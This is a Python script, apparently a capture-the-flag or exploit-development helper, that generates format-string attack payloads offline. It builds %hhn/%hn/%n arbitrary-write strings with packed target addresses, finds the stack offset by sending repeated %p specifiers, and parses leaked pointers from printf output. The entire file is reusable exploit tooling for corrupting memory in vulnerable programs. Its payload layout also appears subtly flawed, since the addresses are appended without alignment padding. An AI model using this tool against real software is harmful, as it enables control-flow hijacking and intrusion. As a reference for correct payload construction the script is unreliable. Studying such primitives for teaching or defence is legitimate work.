#!/usr/bin/env python3
"""Format-string helpers: leak parsing and byte-wise %hhn writes.

No pwntools required.  The tool builds payload *text* for a local exploit
script; it does not connect to anything.  Addresses are packed little-endian
for x86-64 by default (use --bits 32 for 32-bit targets).

Examples:
    # Where does our buffer start on the stack?  Look for 0x41414141...
    python format_string_extract.py --find-offset --marker AAAA

    # Write 0x4011a6 to 0x404060, 6 bytes at a time (one %hhn per byte)
    python format_string_extract.py --write 0x404060:0x4011a6 --offset 8
"""
from __future__ import annotations

import argparse
import struct


def p64(value: int) -> bytes:
    return struct.pack("<Q", value & 0xFFFFFFFFFFFFFFFF)


def p32(value: int) -> bytes:
    return struct.pack("<I", value & 0xFFFFFFFF)


def parse_leaks(text: str) -> list[tuple[int, int]]:
    """Extract ``0x...`` values from printf output, with their argument index."""
    out = []
    for i, token in enumerate(text.split()):
        token = token.strip(".,;:()[]")
        if token.lower().startswith("0x"):
            try:
                out.append((i, int(token, 16)))
            except ValueError:
                continue
    return out


def build_write(addr: int, value: int, offset: int, bits: int = 64, width: int = 1) -> bytes:
    """Build a %hhn/%hn/%n payload writing *value* at *addr*.

    ``width`` is 1, 2, 4 or 8 bytes per write.  Addresses are appended after the
    format string; the argument index of the first address is *offset*.
    """
    pack = p64 if bits == 64 else p32
    nbytes = value.bit_length() // 8 + 1
    nbytes = max(width, min(nbytes, 8))
    chunks = []
    for i in range(0, nbytes, width):
        chunk = (value >> (8 * i)) & ((1 << (8 * width)) - 1)
        chunks.append((addr + i, chunk))

    # Sort so printf's running character count only increases.
    chunks.sort(key=lambda c: c[1])
    fmt = b""
    written = 0
    addrs = b""
    spec = {1: b"hhn", 2: b"hn", 4: b"n", 8: b"lln"}[width]
    for idx, (where, what) in enumerate(chunks):
        delta = (what - written) % (1 << (8 * width))
        if delta:
            fmt += b"%" + str(delta).encode() + b"c"
        fmt += b"%" + str(offset + idx).encode() + b"$" + spec
        written = what
        addrs += pack(where)
    return fmt + addrs


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(
        description="Build/parse format-string primitives offline (no target contact).",
    )
    ap.add_argument("--find-offset", action="store_true",
                    help="print the %%p index where a marker lands (manual step)")
    ap.add_argument("--marker", default="AAAAAAAA", help="marker used by --find-offset")
    ap.add_argument("--write", help="ADDR:VALUE, e.g. 0x404060:0x4011a6")
    ap.add_argument("--offset", type=int, default=8, help="first stack argument index")
    ap.add_argument("--bits", type=int, choices=(32, 64), default=64)
    ap.add_argument("--width", type=int, choices=(1, 2, 4, 8), default=1,
                    help="bytes per %%hhn/%%hn/%%n write")
    ap.add_argument("--parse", help="printf output file to scan for leaked 0x values")
    args = ap.parse_args(argv)

    if args.find_offset:
        print(f"Send: {args.marker}." + ".%p" * 24)
        print("Count the %p outputs left-to-right; the index of "
              f"0x{int.from_bytes(args.marker.encode()[:8].ljust(8, b'X'), 'little'):x} "
              "is your --offset.")
        return 0

    if args.parse:
        text = open(args.parse, "r", errors="replace").read()
        for idx, val in parse_leaks(text):
            print(f"arg[{idx}] = 0x{val:x}")
        return 0

    if args.write:
        try:
            addr_s, val_s = args.write.split(":", 1)
            addr, value = int(addr_s, 0), int(val_s, 0)
        except ValueError:
            ap.error("--write expects ADDR:VALUE")
        payload = build_write(addr, value, args.offset, args.bits, args.width)
        print(repr(payload))
        print("hex:", payload.hex())
        return 0

    ap.print_help()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
